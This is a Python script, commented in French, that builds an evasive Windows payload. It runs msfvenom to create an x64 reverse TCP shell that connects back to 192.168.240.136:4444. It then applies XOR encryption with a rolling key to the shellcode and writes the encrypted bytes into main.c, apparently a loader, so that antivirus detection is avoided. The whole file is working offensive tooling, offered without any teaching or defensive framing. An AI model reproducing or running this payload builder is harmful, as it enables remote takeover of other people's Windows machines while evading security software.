import subprocess
import re
import random

def generate_shellcode(lhost, lport):
    print("[+] Génération du shellcode...")
    cmd = f"msfvenom -p windows/x64/shell_reverse_tcp LHOST={lhost} LPORT={lport} -f c"
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    if result.returncode != 0:
        print("[-] Erreur lors de la génération du shellcode !")
        return None
    print("[+] Shellcode généré avec succès !")
    return extract_shellcode(result.stdout)

def extract_shellcode(msf_output):
    shellcode = re.findall(r'\\x[0-9a-fA-F]{2}', msf_output)
    return [int(byte.replace('\\x', ''), 16) for byte in shellcode]

def xor_encrypt(shellcode, key):
    encrypted_shellcode = []
    for i, byte in enumerate(shellcode):
        # Appliquer XOR avec une clé différente pour chaque byte
        dynamic_key = key ^ (i + 0x33)  # Ajouter un décalage à la clé pour chaque byte
        encrypted_shellcode.append(byte ^ dynamic_key)
    return encrypted_shellcode

def format_shellcode(shellcode):
    return ', '.join(f'0x{(byte % 256):02X}' for byte in shellcode)

def update_c_file(encrypted_shellcode):
    with open("main.c", "r") as f:
        print("[+] Ouverture du fichier C...")
        c_code = f.read()
    
    new_code = re.sub(r'unsigned char shellcode\[\] = \{.*?\};',
                       f'unsigned char shellcode[] = {{ {encrypted_shellcode} }};',
                       c_code, flags=re.DOTALL)
    
    with open("main.c", "w") as f:
        f.write(new_code)
    
    print("[+] Le shellcode chiffré a été inséré dans le fichier C.")

def main():
    LHOST = "192.168.240.136"
    LPORT = "4444"
    key1 = 0xAA  # Clé initiale de XOR, mais sera modifiée au fur et à mesure du chiffrement
    
    shellcode = generate_shellcode(LHOST, LPORT)
    if not shellcode:
        return
    
    encrypted_shellcode = xor_encrypt(shellcode, key1)
    print("[+] Shellcode chiffré :")
    formatted_shellcode = format_shellcode(encrypted_shellcode)
    update_c_file(formatted_shellcode)
    print("[+] Shellcode XOR ready.")

if __name__ == "__main__":
    main()